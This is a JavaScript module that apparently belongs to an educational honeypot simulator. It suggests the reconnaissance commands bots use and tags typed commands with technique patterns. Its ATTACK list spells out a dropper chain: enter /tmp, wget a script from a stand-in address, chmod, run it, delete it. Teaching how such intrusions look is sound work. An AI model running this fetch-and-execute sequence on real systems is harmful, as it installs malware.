/**
 * What to suggest next, and what a session amounted to.
 */

// Real commands from the honeypot that the simulated shell answers, written
// exactly as bots write them so that the counts match. The order here is only
// the fallback: suggestions are sorted by the live counts.
export const LOOK_AROUND = [
  "uname -s -v -n -r -m",
  "whoami",
  "uname -a",
  "uname -m",
  "lscpu | grep Model",
  "top",
  "w",
  "cat /proc/cpuinfo | grep model | grep name | wc -l",
  "ls -lh $(which ls)",
  "crontab -l",
  "free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'",
  "hostname",
  "id",
  "cat /proc/cpuinfo",
  "uptime",
  "pwd",
  "ps | grep '[Mm]iner'",
  "cat /etc/os-release",
  "ls -la /",
  "history | tail -5",
];

// The address is from a range reserved for documentation (RFC 5737). Nothing
// is fetched from it, but a real one has no business in an example either.
const PAYLOAD_URL = "http://198.51.100.7/bins.sh";

/** The attack most droppers here carry out, one step at a time. */
export const ATTACK = [
  { command: "cd /tmp", done: (line) => /\bcd\s+\/(?:tmp|var\/tmp|dev\/shm)\b/.test(line) },
  { command: `wget ${PAYLOAD_URL}`, done: (line) => /\b(?:wget|curl)\s/.test(line) },
  { command: "chmod +x bins.sh", done: (line) => /\bchmod\s/.test(line) },
  { command: "./bins.sh", done: (line) => /(?:^|[\s;&|])(?:\.\/|sh\s+)\S/.test(line) },
  { command: "rm -rf bins.sh", done: (line) => /\brm\s/.test(line) },
  { command: "exit", done: () => false },
];

/**
 * @param {string[]} typed                lines run so far
 * @param {Array<{ command: string, total: number|string }>} rows  the command leaderboard
 * @returns {{ look: Array<{ command: string, total: number|null }>, attack: { command: string }|null }}
 */
export function suggest(typed, rows = []) {
  const totals = new Map(rows.map((r) => [r.command, Number(r.total)]));
  const used = new Set(typed);
  const look = LOOK_AROUND.filter((c) => !used.has(c))
    .map((command) => ({ command, total: totals.get(command) ?? null }))
    .sort((a, b) => (b.total ?? -1) - (a.total ?? -1));
  // The step after the furthest one taken, so skipping ahead is not undone.
  let next = 0;
  ATTACK.forEach((step, i) => {
    if (typed.some(step.done)) next = i + 1;
  });
  return { look, attack: ATTACK[Math.min(next, ATTACK.length - 1)] };
}

/** The API's technique patterns, ready to test commands with. */
export function compileTechniques(catalogue) {
  return catalogue.flatMap(({ id, name, patterns }) => {
    try {
      return patterns?.length ? [{ id, name, patterns: patterns.map((p) => new RegExp(p.source, p.flags)) }] : [];
    } catch {
      // A pattern this browser does not know: no tag beats a crash.
      return [];
    }
  });
}

export const techniquesIn = (line, compiled) =>
  compiled.filter((t) => t.patterns.some((p) => p.test(line))).map((t) => t.id);

/**
 * The recap: one row per distinct command, in the order first run, with the
 * comparison and techniques of each.
 *
 * @param {Array<{ line: string, found?: object|null, tags: string[], meaning: string|null }>} entries
 */
export function recap(entries) {
  const rows = new Map();
  for (const e of entries) {
    const row = rows.get(e.line);
    if (row) row.times += 1;
    else rows.set(e.line, { ...e, times: 1 });
  }
  const steps = [...rows.values()];
  return {
    steps,
    // How many a bot has also run, word for word or at another address.
    shared: steps.filter((s) => (s.found?.exact?.total ?? 0) > 0 || (s.found?.template?.total ?? 0) > 0).length,
    lookedUp: steps.filter((s) => s.found).length,
    techniques: [...new Set(steps.flatMap((s) => s.tags))],
  };
}

/** Programs the visitor's session and a real one have in common. */
export function inCommon(programs, events, limit = 5) {
  const text = events.map((e) => e.command).filter(Boolean).join("\n");
  return programs
    .filter((p) => !["echo", "exit", "help", "clear", "["].includes(p))
    .filter((p) => new RegExp(`(?:^|[\\s;&|(/])${p.replace(/[^\w-]/g, "\\$&")}(?=[\\s;&|)]|$)`, "m").test(text))
    .slice(0, limit);
}
